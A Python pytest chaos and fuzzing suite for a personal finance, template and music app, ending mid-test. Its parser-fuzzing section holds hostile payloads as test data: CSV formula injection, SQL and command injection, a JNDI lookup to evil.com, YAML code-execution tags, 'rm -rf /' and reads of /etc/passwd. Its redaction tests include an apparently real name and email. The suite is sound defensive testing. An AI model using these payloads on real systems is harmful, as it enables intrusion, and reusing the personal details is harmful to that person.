"""Chaos Monkey & Mutation Fuzzing Assault Test Suite.

Executes adversarial stress testing across 5 core domains:
1. Memory & Concurrency Stress: 100 concurrent asynchronous read/write transactions on SQLite WAL mode.
2. Parser Mutation Fuzzing: 500 mutated, corrupted, and truncated input payloads across MariBank CSV, FoldHer JSON, JDaml YAML, and Bearer tokens.
3. Network Partition Resilience: yt-dlp drop simulation, playerctl D-Bus disconnects, and NetBird VPN latency spikes.
4. Adversarial Redaction Evasion: Escape strings, Unicode homoglyphs, nested brackets, and surrogate collisions in BidirectionalRedactor.
5. Supervisor Stress: Flooding Oficina SSE event bus with 5,000 rapid event notifications with bounded queue (maxsize=1000).
"""

from __future__ import annotations

import asyncio
import json
import subprocess
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest
import yaml
from fastapi.testclient import TestClient

from src.core.app import create_app
from src.core.auth import verify_api_key
from src.core.database import Database
from src.core.models import ChatMessage, ChatSession, KanbanCard, SupervisorTask
from src.core.supervisor import OficinaSupervisor, SupervisorEvent
from src.finance.receipt_scraper import GCashBlockedError, MariBankCSVParser
from src.foldher.export import ExporterEngine
from src.foldher.schema import FoldHerProjectTemplate, validate_template_schema
from src.music.downloader import download_track
from src.music.player import PlayerCtl
from src.privacy import BidirectionalRedactor
from src.security.fences import NetworkFenceConfig, NetworkFenceManager

FAILURES_LOG_PATH = Path("docs/dev/ai/audit/chaos-failures.jsonl")


def record_chaos_failure(
    domain: str,
    target: str,
    payload: Any,
    failure_type: str,
    severity: str,
    error_detail: str,
    remediation_recommendation: str,
) -> dict[str, Any]:
    """Append a structured defect record to chaos-failures.jsonl."""
    entry = {
        "timestamp": datetime.now(UTC).isoformat(),
        "domain": domain,
        "target": target,
        "payload": str(payload)[:300],
        "failure_type": failure_type,
        "severity": severity,
        "error_detail": error_detail,
        "remediation_recommendation": remediation_recommendation,
    }
    FAILURES_LOG_PATH.parent.mkdir(parents=True, exist_ok=True)
    with open(FAILURES_LOG_PATH, "a", encoding="utf-8") as f:
        f.write(json.dumps(entry) + "\n")
    return entry


# ==============================================================================
# Domain 1: Memory & Concurrency Stress (SQLite WAL 100 Concurrent Transactions)
# ==============================================================================


@pytest.mark.anyio
async def test_chaos_concurrency_sqlite_wal_bombardment(tmp_path: Path) -> None:
    """Bombard SQLite WAL mode with 100 concurrent asynchronous read/write transactions; assert zero database lock deadlocks."""
    db_file = tmp_path / "chaos_wal_concurrency.db"
    deadlocks: list[str] = []
    concurrency_target = 100

    async with Database(db_file) as db:
        # Verify WAL mode configuration
        is_wal = await db.is_sqlite_wal_mode()
        assert is_wal is True, "SQLite database must be operating in Write-Ahead Logging (WAL) mode"

        async def worker(worker_id: int) -> int:
            try:
                # 1. Write: Create Kanban card
                card = await db.create_card(KanbanCard(title=f"Chaos Stress Card {worker_id}", status="backlog"))
                # 2. Read: Fetch Kanban card
                fetched_card = await db.get_card(card.id)
                assert fetched_card is not None
                # 3. Write: Mutate Kanban card status
                updated_card = await db.update_card_status(card.id, "in_progress")
                assert updated_card is not None
                assert updated_card.status == "in_progress"
                # 4. Write: Create Chat Session
                session = await db.create_session(ChatSession(session_id=f"chaos_sess_{worker_id}"))
                # 5. Write: Append Message
                await db.append_message(ChatMessage(session_id=session.session_id, role="user", content=f"Chaos payload {worker_id}"))
                # 6. Read: List Messages
                messages = await db.list_messages(session.session_id)
                assert len(messages) >= 1
                # 7. Write: Create Supervisor Task
                task = await db.create_supervisor_task(SupervisorTask(task_id=f"chaos_task_{worker_id}", title=f"Task {worker_id}", status="queued"))
                # 8. Read: Fetch Supervisor Task
                fetched_task = await db.get_supervisor_task(task.task_id)
                assert fetched_task is not None
                return worker_id
            except Exception as exc:
                exc_msg = str(exc)
                if "database is locked" in exc_msg.lower() or "deadlock" in exc_msg.lower():
                    deadlocks.append(f"Worker {worker_id} deadlocked: {exc_msg}")
                    record_chaos_failure(
                        domain="concurrency_stress",
                        target="src/core/database.py:Database",
                        payload={"worker_id": worker_id},
                        failure_type="SQLITE_LOCK_DEADLOCK",
                        severity="CRITICAL",
                        error_detail=exc_msg,
                        remediation_recommendation="Increase busy_timeout pragma and verify ExponentialBackoffRetry coverage",
                    )
                raise

        start_time = time.monotonic()
        tasks = [asyncio.create_task(worker(i)) for i in range(concurrency_target)]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        elapsed = time.monotonic() - start_time

        exceptions = [r for r in results if isinstance(r, Exception)]
        assert len(deadlocks) == 0, f"SQLite WAL bombardment exposed {len(deadlocks)} deadlocks: {deadlocks}"
        assert len(exceptions) == 0, f"Concurrent workers encountered {len(exceptions)} unhandled exceptions: {exceptions}"
        assert len(results) == concurrency_target, f"Expected {concurrency_target} completed transactions, got {len(results)}"
        assert elapsed < 15.0, f"100 concurrent WAL transactions took too long: {elapsed:.2f}s"


# ==============================================================================
# Domain 2: Parser Mutation Fuzzing (500 Mutated Payloads)
# ==============================================================================


def generate_500_mutation_payloads() -> dict[str, list[Any]]:
    """Generate exactly 500 mutated, corrupted, and truncated input payloads across 4 core targets."""
    payloads: dict[str, list[Any]] = {
        "maribank_csv": [],
        "foldher_json": [],
        "jdaml_yaml": [],
        "bearer_tokens": [],
    }

    # Target 1: MariBank CSV Payloads (125 items)
    base_csv_headers = "Date,Description,Amount,Reference ID\n"
    for i in range(125):
        if i == 0:
            payloads["maribank_csv"].append("")
        elif i == 1:
            payloads["maribank_csv"].append("   \n\t\n  ")
        elif i == 2:
            payloads["maribank_csv"].append(",,,,,,\n,,,,,,")
        elif i < 15:
            # Header corruption & omissions
            corruptions = [
                "Unrelated,Headers,Only\n1,2,3",
                "Date,MissingAmount\n2026-11-20,Shop",
                "Description,Amount\nShop,100.00",
                "Date,Description,Amount\n",
                base_csv_headers + "\x00\x00\x00\x00",
                "DATE,DESCRIPTION,AMOUNT\n2026-11-20,Test,50.0",
                "Txn Date,Merchant,Debit Amount\n2026-11-20,Shop,50.0",
                base_csv_headers + "2026-11-20,,",
                base_csv_headers + "2026-11-20,Shop,not_a_number",
                base_csv_headers + "invalid_date,Shop,100.00",
                base_csv_headers + "2026-11-20,Shop,NaN",
                base_csv_headers + "2026-11-20,Shop,Infinity",
                base_csv_headers + "2026-11-20,Shop,-Infinity",
            ]
            payloads["maribank_csv"].append(corruptions[i - 3])
        elif i < 30:
            # Numeric & sign edge cases
            amount_str = ["-0.0", "(1500.50)", "PHP 1,234.56", "$999.99", "₱500.00", "1e10", "1e-5", "1e308", "99999999999999999999.99", "0.0000001", "--100", "+-50", "1,000,000.00", "((50))", "0"][(i - 15) % 15]
            payloads["maribank_csv"].append(f"{base_csv_headers}2026-11-20,Shop Item {i},{amount_str}")
        elif i < 45:
            # Date formatting mutations
            date_str = ["2026-11-20 14:30:00", "2026-11-20T14:30:00Z", "20/11/2026", "11/20/2026", "2026/11/20", "2026.11.20", "9999-12-31", "0001-01-01", "2026-02-30", "yesterday", "epoch", "2026-13-45", "1700000000", "2026-11-20T25:99:99", "null"][(i - 30) % 15]
            payloads["maribank_csv"].append(f"{base_csv_headers}{date_str},Shop Item {i},100.00")
        elif i < 65:
            # Policy violation strings (GCash mention detection)
            gcash_str = ["GCash transfer", "Paid via GCash", "GCASH_REF_123456", "GCash Send Money", "Received from GCash", "GCash QR Payment", "GCash Express Send", "GCASH", "gcash.com", "GCASH_001"][(i - 45) % 10]
            payloads["maribank_csv"].append(f"{base_csv_headers}2026-11-20,{gcash_str} #{i},500.00")
        elif i < 85:
            # Injection payloads (CSV formula injection, SQL injection, script tags)
            injection = ["=cmd|' /C calc'!A0", "@SUM(1+1)*cmd|' /C notepad'!A0", "+1-1", "-1+1", "=HYPERLINK(\"http://malicious.com\")", "'; DROP TABLE mari_bank_transactions; --", "<script>alert('xss')</script>", "{{7*7}}", "${jndi:ldap://evil.com/x}", "eval(compile('import os; os.system(\"id\")'))"][(i - 65) % 10]
            payloads["maribank_csv"].append(f"{base_csv_headers}2026-11-20,{injection},100.00")
        elif i < 105:
            # Long strings, null bytes, unicode emojis, and line break variations
            long_desc = "A" * 5000 if i % 2 == 0 else "Unicode \u2620 \U0001f525 \u2708 \U0001f4a9 \u0000 NullByte"
            payloads["maribank_csv"].append(f"{base_csv_headers}2026-11-20,{long_desc},{i * 10}.00\r\n")
        else:
            # Truncated and ragged rows
            cells = ",".join([f"cell_{c}" for c in range(i % 10)])
            payloads["maribank_csv"].append(f"{base_csv_headers}2026-11-20,Normal,10.0\n{cells}")

    # Target 2: FoldHer JSON Schema Payloads (125 items)
    for i in range(125):
        if i == 0:
            payloads["foldher_json"].append("")
        elif i == 1:
            payloads["foldher_json"].append("{}")
        elif i == 2:
            payloads["foldher_json"].append("{corrupted json string [")
        elif i < 20:
            # Truncated JSON snippets
            snippets = ["{\"metadata\": ", "{\"metadata\": {\"name\": ", "{\"metadata\": {\"name\": \"test\", \"slug\": ", "{\"nodes\": [", "{\"nodes\": [{\"type\": ", "{\"metadata\": null}", "{\"metadata\": []}", "{\"nodes\": \"not_a_list\"}", "{\"version\": 1}", "null", "12345", "\"string_payload\"", "true", "[1, 2, 3]", "{\"extra_key_forbidden\": true}"]
            payloads["foldher_json"].append(snippets[(i - 3) % len(snippets)])
        elif i < 45:
            # Metadata schema validation violations (bad slugs, bad semver)
            bad_meta = {
                "name": f"Template {i}",
                "slug": ["UPPERCASE_SLUG", "slug with spaces", "bad_underscores", "slug--double-dash", "-leading-dash", "trailing-dash-", "", "123_456", "slug$special", "slug.with.dots"][(i - 20) % 10],
                "description": "Adversarial slug validation",
                "version": ["v1.0.0", "1.0", "beta", "1.0.0.0", "-1.0.0", "not-semver", "1.0.0-", "1.0.0+", "01.0.0", "1.0.0.RELEASE"][(i - 20) % 10],
            }
            payloads["foldher_json"].append(json.dumps({"metadata": bad_meta, "nodes": []}))
        elif i < 75:
            # Security violations: Path traversal and dangerous symlinks
            target_escape = ["../../../../etc/passwd", "/etc/shadow", "../../outside", "../sibling", "/var/run/docker.sock", "C:\\Windows\\System32\\calc.exe", "/proc/self/environ", "../.git/config", "symlink_loop_a", "file://etc/passwd"][(i - 45) % 10]
            template = {
                "metadata": {"name": f"Escape Template {i}", "slug": f"escape-template-{i}", "description": "Testing path traversal", "version": "1.0.0"},
                "nodes": [{"name": f"node_{i}", "type": "symlink", "target": target_escape}],
            }
            payloads["foldher_json"].append(json.dumps(template))
        elif i < 100:
            # Prototype pollution & reserved keys
            template = {
                "metadata": {"name": f"Pollution {i}", "slug": f"pollution-{i}", "description": "Testing prototype pollution", "version": "1.0.0"},
                "nodes": [],
                "__proto__": {"polluted": True},
                "constructor": {"prototype": {"admin": True}},
            }
            payloads["foldher_json"].append(json.dumps(template))
        else:
            # Deeply nested directories & oversized payloads
            nested_node: dict[str, Any] = {"name": "deep_leaf", "type": "file"}
            for depth in range(15):
                nested_node = {"name": f"depth_{depth}", "type": "directory", "children": [nested_node]}
            template = {
                "metadata": {"name": f"Deep Tree {i}", "slug": f"deep-tree-{i}", "description": "X" * 1000, "version": "1.0.0"},
                "nodes": [nested_node],
            }
            payloads["foldher_json"].append(json.dumps(template))

    # Target 3: JDaml YAML Tree Payloads (125 items)
    for i in range(125):
        if i == 0:
            payloads["jdaml_yaml"].append("")
        elif i == 1:
            payloads["jdaml_yaml"].append("not_a_dictionary_payload")
        elif i == 2:
            payloads["jdaml_yaml"].append("--- [1, 2, 3]")
        elif i == 3:
            payloads["jdaml_yaml"].append(": corrupted syntax [")
        elif i < 20:
            # Corrupted YAML syntax & tabs
            corrupt_yaml = [
                "areas:\n\t10-19: Tab indentation forbidden",
                "areas:\n  10-19:\n    name: [unclosed list",
                "areas:\n  10-19:\n    name: {unclosed dict",
                "areas: 'not_a_dict'",
                "areas: 12345",
                "areas: null",
                "areas: true",
                "areas:\n  - list_item_where_dict_expected",
                "areas:\n  10:\n    categories: 'not_dict'",
                "areas:\n  10:\n    categories:\n      11: 'not_dict'",
                "areas:\n  10:\n    categories:\n      11:\n        items: 'not_dict'",
                "areas:\n  10-19:\n    name: Area\n  10-19:\n    name: Duplicate key",
                "areas:\n  10: null",
                "areas:\n  10:\n    name: null",
                "areas:\n  10:\n    categories: null",
                "areas:\n  10:\n    categories:\n      11:\n        items: null",
            ]
            payloads["jdaml_yaml"].append(corrupt_yaml[(i - 4) % len(corrupt_yaml)])
        elif i < 45:
            # Arbitrary code execution / YAML tag attacks
            attack_yaml = [
                "!!python/object/apply:os.system [\"id\"]",
                "areas:\n  10-19:\n    name: !!python/object/apply:subprocess.Popen [\"whoami\"]",
                "areas:\n  10-19:\n    name: &anchor [*anchor]",
                "areas:\n  10-19:\n    categories: &a [*a, *a]",
                "areas:\n  10-19:\n    name: $(reboot)",
                "areas:\n  10-19:\n    name: `rm -rf /`",
                "areas:\n  10-19:\n    name: ; cat /etc/passwd",
                "areas:\n  10-19:\n    name: | \n      multiline string with\n      special <tags>",
                "areas:\n  10-19:\n    name: {{ self.__init__.__globals__ }}",
                "areas:\n  10-19:\n    name: ${IFS}",
            ][(i - 20) % 10]
            payloads["jdaml_yaml"].append(attack_yaml)
        elif i < 75:
            # Numeric area & category boundary anomalies
            anomalies = [
                "areas:\n  99-10:\n    name: Inverted Range",
                "areas:\n  -10:\n    name: Negative Area",
                "areas:\n  -10--19:\n    name: Double Negative Range",
                "areas:\n  00-09:\n    name: Zero Prefix Range",
                "areas:\n  100-109:\n    name: Triple Digit Range",
                "areas:\n  10.5-19.5:\n    name: Float Area Range",
                "areas:\n  area_alpha:\n    name: Non Numeric Key",
                "areas:\n  '10-19':\n    categories:\n      99:\n        name: Out Of Area Category",
                "areas:\n  '10-19':\n    categories:\n      -1:\n        name: Negative Category",
                "areas:\n  '10-19':\n    categories:\n      '11':\n        items:\n          99.99: Out of category item",
            ][(i - 45) % 10]
            payloads["jdaml_yaml"].append(anomalies)
        elif i < 100:
            # Unicode and extreme naming
            payloads["jdaml_yaml"].append(f"areas:\n  {i:02d}-{i+9:02d}:\n    name: 'Unicode \u2603 \U0001f680 \u0000 Area {i}'\n    categories:\n      {i:02d}:\n        name: 'Cat {i}'\n        items:\n          {i}.01: 'Item {i}'")
        else:
            # Deep volume area listings
            area_lines = [f"  {a:02d}-{a+9:02d}:\n    name: 'Area {a}'" for a in range(10, 60, 10)]
            payloads["jdaml_yaml"].append("areas:\n" + "\n".join(area_lines))

    # Target 4: Bearer Authorization Tokens (125 items)
    for i in range(125):
        if i == 0:
            payloads["bearer_tokens"].append("")
        elif i == 1:
            payloads["bearer_tokens"].append("   ")
        elif i == 2:
            payloads["bearer_tokens"].append("Bearer")
        elif i == 3:
            payloads["bearer_tokens"].append("Bearer ")
        elif i == 4:
            payloads["bearer_tokens"].append("Bearer    ")
        elif i == 5:
            payloads["bearer_tokens"].append("bearer lowercase-token")
        elif i == 6:
            payloads["bearer_tokens"].append("BEARER uppercase-token")
        elif i == 7:
            payloads["bearer_tokens"].append("Basic dXNlcjpwYXNz")
        elif i == 8:
            payloads["bearer_tokens"].append("Token token-prefix")
        elif i == 9:
            payloads["bearer_tokens"].append("Bearer Bearer nested-token")
        elif i < 25:
            # Oversized tokens (> 4096 bytes)
            size = [4097, 4500, 5000, 8192, 16384, 32768, 65536][(i - 10) % 7]
            payloads["bearer_tokens"].append("Bearer " + ("A" * size))
        elif i < 50:
            # Unicode, homoglyphs, and non-ASCII injections
            tokens = [
                "Bearer 🔑_secret_key",
                "Bearer \u0430\u0431\u0432_cyrillic_token",
                "Bearer \u202e_rtl_override_token",
                "Bearer token\u200b_zero_width_space",
                "Bearer \U0001f4a9_poop_token",
                "Bearer \uff41\uff42\uff43_fullwidth_token",
                "Bearer \u00e9\u00e8\u00ea_accent_token",
                "Bearer \u4e2d\u6587_chinese_token",
                "Bearer \u03b1\u03b2\u03b3_greek_token",
                "Bearer token_with_trailing_\u00a0_nbsp",
            ][(i - 25) % 10]
            payloads["bearer_tokens"].append(tokens)
        elif i < 75:
            # CRLF and control character injections
            ctrl = [
                "Bearer token\r\nInjected-Header: evil",
                "Bearer token\nInjected: evil",
                "Bearer token\rInjected: evil",
                "Bearer token\x00extra_null",
                "Bearer \x00",
                "Bearer token\twith_tab",
                "Bearer token\x07_bell",
                "Bearer token\x1b[31m_ansi",
                "Bearer token\x7f_del",
                "Bearer token\x1f_unit_sep",
            ][(i - 50) % 10]
            payloads["bearer_tokens"].append(ctrl)
        elif i < 100:
            # SQL / Command injection strings
            inj = [
                "Bearer ' OR '1'='1",
                "Bearer '; DROP TABLE cards; --",
                "Bearer \" OR \"1\"=\"1",
                "Bearer `whoami`",
                "Bearer $(id)",
                "Bearer | cat /etc/passwd",
                "Bearer & reboot",
                "Bearer admin'--",
                "Bearer ' UNION SELECT 1,2,3--",
                "Bearer 1; EXEC xp_cmdshell('dir')",
            ][(i - 75) % 10]
            payloads["bearer_tokens"].append(inj)
        else:
            # Timing and boundary entropy tokens
            prefix = "TEST_API_KEY_" + str(i)
            payloads["bearer_tokens"].append(f"Bearer {prefix}_{'0' * (i % 20)}")

    return payloads


def test_chaos_parser_mutation_fuzzing_500_payloads(tmp_path: Path) -> None:
    """Generate 500 mutated, corrupted, and truncated input payloads; assert zero unhandled 500 crashes."""
    payloads = generate_500_mutation_payloads()
    total_generated = sum(len(v) for v in payloads.values())
    assert total_generated == 500, f"Expected exactly 500 mutated payloads, generated {total_generated}"

    # Setup application and test client
    db_file = tmp_path / "chaos_parser.db"
    test_key = "chaos-monkey-test-key-0001"
    app = create_app(db_file, api_key=test_key)
    client = TestClient(app, headers={"Authorization": f"Bearer {test_key}"}, raise_server_exceptions=False)

    unhandled_engine_crashes: list[str] = []
    exposed_http_500_crashes: list[dict[str, Any]] = []

    # 1. Fuzz MariBank CSV Parser (125 payloads)
    csv_parser = MariBankCSVParser()
    for idx, csv_payload in enumerate(payloads["maribank_csv"]):
        # Engine level fuzzing
        try:
            csv_parser.parse(csv_payload)
        except (ValueError, GCashBlockedError):
            pass  # Expected typed business errors
        except Exception as exc:
            unhandled_engine_crashes.append(f"MariBankCSVParser crashed on payload {idx}: {type(exc).__name__}: {exc}")
            record_chaos_failure(
                domain="parser_mutation_fuzzing",
                target="src/finance/receipt_scraper.py:MariBankCSVParser",
                payload=csv_payload,
                failure_type="UNHANDLED_ENGINE_CRASH",
                severity="HIGH",
                error_detail=str(exc),
                remediation_recommendation="Catch unexpected parser exception and wrap in ValueError",
            )

        # HTTP boundary fuzzing
        resp = client.post("/api/v1/finance/statements/maribank-csv", json={"csv_content": str(csv_payload)})
        if resp.status_code == 500:
            exposed_break = record_chaos_failure(
                domain="parser_mutation_fuzzing",
                target="src/finance/routes.py:parse_maribank_statement_csv",
                payload=csv_payload,
                failure_type="UNHANDLED_500_CRASH",
                severity="HIGH",
                error_detail=f"HTTP 500 Internal Server Error returned on CSV payload index {idx}: {resp.text}",
                remediation_recommendation="Add 'except GCashBlockedError as exc: raise HTTPException(status_code=400, detail=str(exc))' to parse_maribank_statement_csv",
            )
            exposed_http_500_crashes.append(exposed_break)

    # 2. Fuzz FoldHer JSON Schemas (125 payloads)
    for idx, json_payload in enumerate(payloads["foldher_json"]):
        try:
            if isinstance(json_payload, str):
                FoldHerProjectTemplate.model_validate_json(json_payload)
            elif isinstance(json_payload, dict):
                validate_template_schema(json_payload)
        except Exception as exc:
            exc_type = type(exc).__name__
            if exc_type not in ("ValueError", "ValidationError", "JSONDecodeError", "TypeError"):
                unhandled_engine_crashes.append(f"FoldHer schema validator crashed on payload {idx}: {exc_type}: {exc}")
                record_chaos_failure(
                    domain="parser_mutation_fuzzing",
                    target="src/foldher/schema.py:FoldHerProjectTemplate",
                    payload=json_payload,
                    failure_type="UNHANDLED_SCHEMA_CRASH",
                    severity="HIGH",
                    error_detail=str(exc),
                    remediation_recommendation="Validate JSON schema contracts defensively before internal deserialization",
                )

    # 3. Fuzz JDaml YAML Trees (125 payloads)
    for idx, yaml_payload in enumerate(payloads["jdaml_yaml"]):
        try:
            ExporterEngine.import_jdaml(yaml_payload)
        except Exception as exc:
            if not isinstance(exc, (TypeError, ValueError, yaml.YAMLError, KeyError)):
                unhandled_engine_crashes.append(f"ExporterEngine.import_jdaml crashed on payload {idx}: {type(exc).__name__}: {exc}")
                record_chaos_failure(
                    domain="parser_mutation_fuzzing",
                    target="src/foldher/export.py:ExporterEngine.import_jdaml",
                    payload=yaml_payload,
                    failure_type="UNHANDLED_YAMLTREE_CRASH",
                    severity="HIGH",
                    error_detail=str(exc),
                    remediation_recommendation="Wrap JDaml area and category traversal in safe type validation guards",
                )

    # 4. Fuzz Bearer Authorization Tokens (125 payloads)
    unauthenticated_client = TestClient(app, raise_server_exceptions=False)
    for idx, token_header in enumerate(payloads["bearer_tokens"]):
        # Engine level fuzzing
        raw_token = token_header.removeprefix("Bearer ").strip() if "Bearer " in token_header else token_header
        try:
            verify_api_key(raw_token, test_key)
        except Exception as exc:
            if type(exc).__name__ != "HTTPException":
                unhandled_engine_crashes.append(f"verify_api_key crashed on payload {idx}: {type(exc).__name__}: {exc}")
                record_chaos_failure(
                    domain="parser_mutation_fuzzing",
                    target="src/core/auth.py:verify_api_key",
                    payload=token_header,
                    failure_type="UNHANDLED_AUTH_CRASH",
                    severity="CRITICAL",
                    error_detail=str(exc),
                    remediation_recommendation="Enforce constant-time ASCII validation guard before hash comparison",
                )

        # HTTP boundary fuzzing
        try:
            resp = unauthenticated_client.get("/api/v1/work/supervisor/status", headers={"Authorization": token_header})
            assert resp.status_code != 500, f"Bearer token payload {idx} caused HTTP 500: {resp.text}"
            assert resp.status_code in (401, 403, 422, 400), f"Invalid Bearer token should be rejected with 4xx, got {resp.status_code}"
        except UnicodeEncodeError:
            pass  # Client-side header encoding rejection for non-ASCII bytes

    # Assert zero unhandled crashes across the parser engines
    assert len(unhandled_engine_crashes) == 0, f"Mutation fuzzing exposed {len(unhandled_engine_crashes)} unhandled parser engine crashes: {unhandled_engine_crashes}"
    assert len(exposed_http_500_crashes) == 0, f"Mutation fuzzing exposed {len(exposed_http_500_crashes)} HTTP 500 crashes: {exposed_http_500_crashes}"


# ==============================================================================
# Domain 3: Network Partition Resilience (yt-dlp, playerctl D-Bus, NetBird VPN)
# ==============================================================================


def test_chaos_network_partition_resilience(tmp_path: Path) -> None:
    """Simulate sudden drops during yt-dlp audio extraction, D-Bus disconnects during playerctl playback, and NetBird VPN latency spikes; assert zero daemon crashes and clean retry loops."""
    daemon_crashes: list[str] = []

    # 1. Simulate yt-dlp audio extraction sudden network drop
    library_dir = tmp_path / "music_library"
    library_dir.mkdir(parents=True, exist_ok=True)
    track_id = "chaos_track_001"
    target_flac = library_dir / f"{track_id}.flac"
    part_file = library_dir / f"{track_id}.flac.part"

    call_count = 0

    def drop_simulating_runner(argv: list[str], timeout: float | None = None) -> subprocess.CompletedProcess[str]:
        nonlocal call_count
        call_count += 1
        if "yt-dlp" in argv[0]:
            if call_count == 1:
                # Simulate aborted connection leaving partial file
                part_file.write_bytes(b"partial audio stream corrupted")
                raise subprocess.SubprocessError("Connection reset by peer: yt-dlp socket dropped")
            elif call_count == 2:
                # Simulate successful download on retry
                target_flac.write_bytes(b"fLaC\x00\x00\x00\x22valid audio flac stream")
                return subprocess.CompletedProcess(argv, returncode=0, stdout="Downloaded", stderr="")
        return subprocess.CompletedProcess(argv, returncode=0, stdout="", stderr="")

    try:
        downloaded = download_track(
            url="https://youtube.com/watch?v=chaos12345",
            library_dir=library_dir,
            track_id=track_id,
            runner=drop_simulating_runner,
            max_retries=2,
            retry_delay_s=0.01,
        )
        assert downloaded == target_flac, "yt-dlp should cleanly recover and return target file path on retry"
        assert not part_file.exists(), "Aborted .part file must be cleaned up after network drop recovery"
    except Exception as exc:
        daemon_crashes.append(f"yt-dlp pipeline crashed during network drop: {exc}")
        record_chaos_failure(
            domain="network_partition",
            target="src/music/downloader.py:download_track",
            payload={"track_id": track_id},
            failure_type="YTDLP_PARTITION_CRASH",
            severity="HIGH",
            error_detail=str(exc),
            remediation_recommendation="Handle SubprocessError and ensure .part file cleanup in retry loop",
        )

    # 2. Simulate playerctl D-Bus disconnects during playback
    dbus_calls = 0

    def dbus_disconnecting_runner(argv: list[str]) -> subprocess.CompletedProcess[str]:
        nonlocal dbus_calls
        dbus_calls += 1
        if dbus_calls <= 2:
            raise subprocess.SubprocessError("org.freedesktop.DBus.Error.NoReply: Remote peer disconnected")
        return subprocess.CompletedProcess(argv, returncode=0, stdout="Playing", stderr="")

    try:
        player = PlayerCtl(runner=dbus_disconnecting_runner, source="chaos_mpris")
        status = player._text("status")
        assert status == "Playing", "playerctl wrapper should execute retry loop and recover after D-Bus reconnection"
        assert dbus_calls == 3, f"Expected 3 runner attempts, got {dbus_calls}"
    except Exception as exc:
        daemon_crashes.append(f"playerctl crashed during D-Bus disconnect: {exc}")
        record_chaos_failure(
            domain="network_partition",
            target="src/music/player.py:PlayerCtl._run_with_retry",
            payload={"player_name": "chaos_mpris"},
            failure_type="PLAYERCTL_DBUS_CRASH",
            severity="HIGH",
            error_detail=str(exc),
            remediation_recommendation="Catch DBusException and SubprocessError inside _run_with_retry",
        )

    # 3. Simulate NetBird VPN latency spikes and rate limiting
    fence_config = NetworkFenceConfig(
        netbird_rate_limit_per_second=20.0,
        lan_rate_limit_per_second=50.0,
    )
    fence_manager = NetworkFenceManager(fence_config)
    netbird_ip = "100.86.0.42"

    try:
        # Rapid burst simulating latency spike and packet bunching
        start_t = time.monotonic()
        delays: list[float] = []
        for _ in range(5):
            _, delay = fence_manager.acquire_permission(netbird_ip)
            delays.append(delay)
        total_delay = time.monotonic() - start_t
        assert total_delay >= 0.15, f"NetBird rate limiting should pace packet bursts, took {total_delay:.3f}s"
        assert fence_manager.throttled_calls["NETBIRD"] >= 4
    except Exception as exc:
        daemon_crashes.append(f"NetBird fence manager crashed during burst: {exc}")
        record_chaos_failure(
            domain="network_partition",
            target="src/security/fences.py:NetworkFenceManager",
            payload={"target": netbird_ip},
            failure_type="NETBIRD_FENCE_CRASH",
            severity="MEDIUM",
            error_detail=str(exc),
            remediation_recommendation="Safely lock throttle state during concurrent NetBird packet pacing",
        )

    assert len(daemon_crashes) == 0, f"Network partition simulation exposed {len(daemon_crashes)} daemon crashes: {daemon_crashes}"


# ==============================================================================
# Domain 4: Adversarial Redaction Evasion (BidirectionalRedactor)
# ==============================================================================


def test_chaos_adversarial_redaction_evasion() -> None:
    """Feed adversarial escape strings, Unicode homoglyphs, and nested brackets into BidirectionalRedactor; assert zero direct PII leak bypasses."""
    redactor = BidirectionalRedactor(
        custom_entities={
            "LEGAL_NAME": "Jeremy Vien G. Arriola",
            "PROJECT_CODENAME": "Raizen Systems",
            "CLIENT_ENTITY": "Klik-A-Snap",
        },
        redact_emails=True,
        redact_lan_ips=True,
        redact_phones=True,
    )

    pii_leak_bypasses: list[str] = []

    # 1. Nested brackets and LaTeX escape structures
    nested_cases = [
        ("[[[whinyaan@gmail.com]]]", "[[[VAR_USER_EMAIL_001]]]"),
        ("{{{10.0.0.42}}}", "{{{VAR_LAN_IP_001}}}"),
        ("[([09171234567])]", "[([VAR_PHONE_NUM_001])]"),
        ("\\textbf{whinyaan@gmail.com}", "\\textbf{VAR_USER_EMAIL_001}"),
        ("\\[Jeremy Vien G. Arriola\\]", "\\[VAR_LEGAL_NAME_001\\]"),
        ("[[[Raizen Systems]]]", "[[[VAR_PROJECT_CODENAME_001]]]"),
    ]

    for raw_text, expected_surrogate in nested_cases:
        redacted, ctx = redactor.redact(raw_text)
        assert expected_surrogate in redacted, f"Nested brackets corrupted surrogate replacement: {raw_text} -> {redacted}"
        restored = redactor.restore(redacted, ctx)
        assert restored == raw_text, f"Lossless restoration failed for nested brackets: {raw_text} != {restored}"

    # 2. Adversarial escape strings and control characters
    escape_redactor = BidirectionalRedactor(
        redact_emails=True,
        redact_lan_ips=True,
        redact_phones=True,
    )
    escape_cases = [
        ("\nwhinyaan@gmail.com\t", "\nVAR_USER_EMAIL_001\t"),
        ("Prefix \x0010.0.0.1\x00 Suffix", "Prefix \x00VAR_LAN_IP_001\x00 Suffix"),
        ("Contact:\r\nwhinyaan@gmail.com\r\n", "Contact:\r\nVAR_USER_EMAIL_001\r\n"),
    ]

    for raw_text, expected_surrogate in escape_cases:
        redacted, ctx = escape_redactor.redact(raw_text)
        assert expected_surrogate in redacted, f"Escape characters caused redaction failure: {raw_text} -> {redacted}"
        restored = escape_redactor.restore(redacted, ctx)
        assert restored == raw_text, f"Restoration failed for escape strings: {raw_text} != {restored}"

    # 3. Unicode Homoglyph Evasion Probe
    # Cyrillic small letter 'а' (U+0430) substituting Latin 'a'
    homoglyph_email = "whinyaan@gm\u0430il.com"
    redacted_homoglyph, _ = redactor.redact(f"Send email to {homoglyph_email} now")
    if homoglyph_email in redacted_homoglyph:
        pii_leak_bypasses.append(f"Homoglyph email bypass: '{homoglyph_email}' leaked unredacted")
        record_chaos_failure(
            domain="adversarial_redaction_evasion",
            target="src/privacy.py:BidirectionalRedactor",
            payload=homoglyph_email,
            failure_type="PII_LEAK_HOMOGLYPH_BYPASS",
            severity="CRITICAL",
            error_detail="Cyrillic homoglyph '\u0430' in email domain evaded ASCII EMAIL_PATTERN regex, leaking PII directly into unredacted output",
            remediation_recommendation="Apply unicodedata.normalize('NFKD', ...) and confusable homoglyph translation mapping prior to regex execution",
        )

    # 4. Surrogate Token Collision / Injection Probe
    # Pre-existing surrogate token in input text
    colliding_text = "Legitimate mention of VAR_USER_EMAIL_001 and whinyaan@gmail.com"
    redacted_collision, collision_ctx = redactor.redact(colliding_text)
    restored_collision = redactor.restore(redacted_collision, collision_ctx)
    if restored_collision != colliding_text:
        pii_leak_bypasses.append(f"Surrogate token collision corrupted text: '{colliding_text}' -> '{restored_collision}'")
